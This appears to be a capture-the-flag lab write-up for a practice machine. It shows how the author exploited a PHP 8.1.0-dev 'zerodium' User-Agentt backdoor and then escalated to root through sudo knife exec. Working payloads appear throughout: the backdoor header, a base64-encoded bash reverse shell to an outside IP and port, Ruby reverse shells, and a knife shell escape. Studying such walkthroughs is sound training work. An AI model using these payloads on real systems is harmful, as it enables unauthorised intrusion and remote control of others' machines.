
IP: 10.129.149.45


nmap: 

![](<images/Pasted image 20261213173946.png>)



website: 

![](<images/Pasted image 20261213180104.png>)


the website is a fairly simple one, there are only two endpoints that I was able to retrieve by fuzzing /server-status and /index.php

index.php already tells us that this website is running php in the backend, we can further check what version it is using wappalyzer but that didnt tell me 8.1.0 is a farely old php version but just research that specific version alone is going to steer you the wrong way.

![](<images/Pasted image 20261213180404.png>)


after examining the web request we can see find the vulnerability of this website 

HTTP/1.1 200 OK
Date: Sun, 13 Dec 2026 23:01:08 GMT
Server: Apache/2.4.41 (Ubuntu)
X-Powered-By: PHP/8.1.0-dev
Vary: Accept-Encoding
Content-Length: 5815
Keep-Alive: timeout=5, max=100
Connection: Keep-Alive
Content-Type: text/html; charset=UTF-8


in the header we can see that the website is powered by PHP/8.1.0-dev which has a critical backdoor RCE vulnerability that I will leverage in this box

### Exploit:

the backdoor vulnerability consist of a mishandled User-Agent argument in our request

by inserting the following header in our request:

```http
User-Agentt: zerodiumsystem('id');
```


we can leverage zerodium to run arbitrary code in the machine examples like in the header above to run any command we want, but we can also the run the following to check if it is vulnerable

```http
zerodiumsleep(5);
```

if the response comes back slower then we can confirm that it is vulnerable and move to the previous header to run commands and get a shell


to get a shell now we can do some obfuscation with the following command:

```bash
echo 'bash -i  >& /dev/tcp/10.10.17.137/5555 0>&1 ' | base64 -w0
```

using the b64 string we can added it our header and get a shell

```http
User-Agentt: zerodiumsystem('echo "YmFzaCAtaSAgPiYgL2Rldi90Y3AvMTAuMTAuMTcuMTM3LzU1NTUgMD4mMSAK" | base64 -d | bash');
```

 and we land a shell as the user james and grab the user flag

![](<images/Pasted image 20261213182019.png>)



### Privesc


now that we have access to the user james we can go in his home directory and give it a ssh pub key so we can ssh into the machine and have a true tty and not have problems running certain commands like we would in a reverse shell

to start off priv esc we check sudo

```bash
sudo -l
```

![](<images/Pasted image 20261213182700.png>)

we see that the user james can run knife as root and its located in /usr/bin

we can use GTFObins to see exactly how can exploit this vulnerability and privesc to root

![](<images/Pasted image 20261213183527.png>)


in it we can see that we can run a knife exec -E '...' and that lets us run any ruby command we want, we can test this and get a ruby reverse shell from revshell.com

```ruby
ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("10.10.17.137",5555))'
```

but this revshell doesnt work, getting an actual revshell turned to be a bit complicated for me using AI can generate a script that will work and we can get the flag using the following command


```bash
sudo /usr/bin/knife exec -E 'require"socket";f=TCPSocket.open("10.10.17.137",5555).fileno;exec"sh -i<&#{f}>&#{f} 2>&#{f}"'
```

but after doing some digging and understanding ruby code a bit better we can simply exec /bin/sh and get a shell as root that way and root the box

```bash
sudo knife exec -E 'exec "/bin/sh"'
```

![](<images/Pasted image 20261213185420.png>)

